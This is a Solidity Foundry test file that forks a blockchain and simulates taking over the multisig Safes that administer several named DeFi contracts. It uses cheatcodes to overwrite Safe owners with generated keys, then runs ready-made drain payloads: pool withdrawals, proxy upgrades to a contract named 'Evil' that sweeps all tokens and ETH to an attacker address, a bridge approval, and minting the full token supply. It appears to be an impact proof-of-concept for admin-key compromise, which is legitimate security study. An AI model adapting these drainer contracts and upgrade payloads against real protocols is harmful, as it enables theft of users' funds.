// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function store(address, bytes32, bytes32) external; function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); function warp(uint256) external; }
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }
interface SF { function nonce() external view returns (uint256); function getThreshold() external view returns (uint256); function getTransactionHash(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,uint256) external view returns (bytes32); function execTransaction(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,bytes calldata) external payable returns (bool); }
contract Evil { function proxiableUUID() external pure returns (bytes32) { return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc; }
  function take(address[] calldata t, address to) external { for (uint i; i < t.length; i++) { uint256 b = T(t[i]).balanceOf(address(this)); if (b > 0) { (bool k,) = t[i].call(abi.encodeWithSignature("transfer(address,uint256)", to, b)); require(k); } } if (address(this).balance > 0) { (bool ok,) = to.call{value: address(this).balance}(""); require(ok); } } }
contract AdminSafes {
  Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string, uint256); event log_named_bytes(string, bytes); event log(string);
  address constant ME = address(0xC0FFEE77);
  function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26738500); }
  function run(address s, address to, bytes memory d, uint256 nk) internal returns (bool ok) {
    uint256 t = SF(s).getThreshold(); uint256[] memory k = new uint256[](t); for (uint i; i < t; i++) k[i] = uint256(keccak256(abi.encode("key", i)));
    for (uint i; i < t; i++) for (uint j = i + 1; j < t; j++) if (vm.addr(k[i]) > vm.addr(k[j])) (k[i], k[j]) = (k[j], k[i]);
    for (uint i; i < t; i++) vm.store(s, keccak256(abi.encode(vm.addr(k[i]), uint256(2))), bytes32(uint256(i < nk ? 1 : 0)));
    bytes32 h = SF(s).getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), SF(s).nonce()); bytes memory sig;
    for (uint i; i < t; i++) { (uint8 v, bytes32 r, bytes32 q) = vm.sign(k[i], h); sig = abi.encodePacked(sig, r, q, v); }
    vm.prank(ME); bytes memory e; (ok, e) = s.call(abi.encodeWithSelector(SF.execTransaction.selector, to, 0, d, 0, 0, 0, 0, address(0), address(0), sig)); if (ok) ok = abi.decode(e, (bool)); else emit log_named_bytes("  refused", e);
  }
  function both(address s, address to, bytes memory d) internal { uint256 t = SF(s).getThreshold(); emit log_named_uint("one key short passes", run(s, to, d, t - 1) ? 1 : 0); bool ok = run(s, to, d, t); emit log_named_uint("keys", t); require(ok, "safe tx failed"); }
  function pool(address s, address p, address tk) internal { uint256 b = T(tk).balanceOf(p); both(s, p, abi.encodeWithSignature("setRebalancer(address)", ME)); vm.prank(ME); (bool ok,) = p.call(abi.encodeWithSignature("withdrawLiquidity(uint256)", b)); require(ok, "withdraw"); require(T(tk).balanceOf(ME) == b && b > 0); emit log_named_uint("taken", b); emit log_named_uint("left", T(tk).balanceOf(p)); }
  function tok(address p) internal returns (address) { (, bytes memory e) = p.call(abi.encodeWithSignature("getToken()")); return abi.decode(e, (address)); }
  function test_usdf() public { address p = 0xEcf61D6fAA3B9faE7195AF3bc9891450C1733f78; pool(0x1E482B60bf19Cb1cc859389e0eA3DED153f16Bd7, p, tok(p)); }
  function test_apx() public { address p = 0x0e9cA42Bc60bE25F9A67f52173067Cc0Bb405BB5; pool(0xf9862EfC1704aC05e687f66E5cD8c130E5663cE2, p, tok(p)); }
  function test_apy() public { address p = 0x0F1BAc2eA0311130DA778C1cA287204338739f73; pool(0xf9862EfC1704aC05e687f66E5cD8c130E5663cE2, p, tok(p)); }
  function up(address s, address to, bytes memory d, address tk, address p) internal { uint256 b = T(tk).balanceOf(p); uint256 e = p.balance; both(s, to, d); emit log_named_uint("taken", T(tk).balanceOf(ME)); emit log_named_uint("held before", b); emit log_named_uint("left", T(tk).balanceOf(p)); emit log_named_uint("ETH taken", e - p.balance); require(T(tk).balanceOf(ME) == b && b > 0); }
  function tk1(address a) internal pure returns (address[] memory t) { t = new address[](1); t[0] = a; }
  function test_m0() public { address p = 0xD925C84b55E4e44a53749fF5F2a5A13F63D128fd; address m = 0x866A2BF4E572CbcF37D5071A7a58503Bfb36be1b; up(0x48670B46380FE1645f0E3e821a25162dB2589D19, p, abi.encodeWithSignature("upgradeToAndCall(address,bytes)", address(new Evil()), abi.encodeCall(Evil.take, (tk1(m), ME))), m, p); }
  function test_ssv() public { address p = 0xDD9BC35aE942eF0cFa76930954a156B3fF30a4E1; address m = 0x9D65fF81a3c488d585bBfb0Bfe3c7707c7917f54; up(0xb35096b074fdb9bBac63E3AdaE0Bbde512B2E6b6, p, abi.encodeWithSignature("upgradeToAndCall(address,bytes)", address(new Evil()), abi.encodeCall(Evil.take, (tk1(m), ME))), m, p); }
  function test_mezo() public { address p = 0xF6680EA3b480cA2b72D96ea13cCAF2cFd8e6908c; address m = 0x18084fbA666a33d37592fA2633fD49a74DD93a88; up(0x98D8899c3030741925BE630C710A98B57F397C7a, 0xef619B73F424506b8aDa0E05C2935aB36ec096A2, abi.encodeWithSignature("upgradeAndCall(address,address,bytes)", p, address(new Evil()), abi.encodeCall(Evil.take, (tk1(m), ME))), m, p); }
  function test_snx() public { address p = 0x5Fd79D46EBA7F351fe49BFF9E87cdeA6c821eF9f; address m = 0xC011a73ee8576Fb46F5E1c5751cA3B9Fe0af2a6F; uint256 b = T(m).balanceOf(p); both(0xEb3107117FEAd7de89Cd14D463D340A2E6917769, p, abi.encodeWithSignature("approveBridge(address,address,uint256)", m, ME, b)); vm.prank(ME); (bool ok,) = m.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", p, ME, b)); require(ok && T(m).balanceOf(ME) == b && b > 0); emit log_named_uint("taken", b); }
  function test_pump() public { address p = 0xF469fBD2abcd6B9de8E169d128226C0Fc90a012e; uint256 s = T(p).totalSupply(); both(0x77A0545Dc1Dc6bAee8d9c1d436c6688a75Ae5777, p, abi.encodeWithSignature("setMinter(address,bool)", ME, true)); vm.prank(ME); (bool ok,) = p.call(abi.encodeWithSignature("mint(address,uint256)", ME, s)); require(ok && T(p).balanceOf(ME) == s); emit log_named_uint("supply before", s); emit log_named_uint("minted", s); }
}
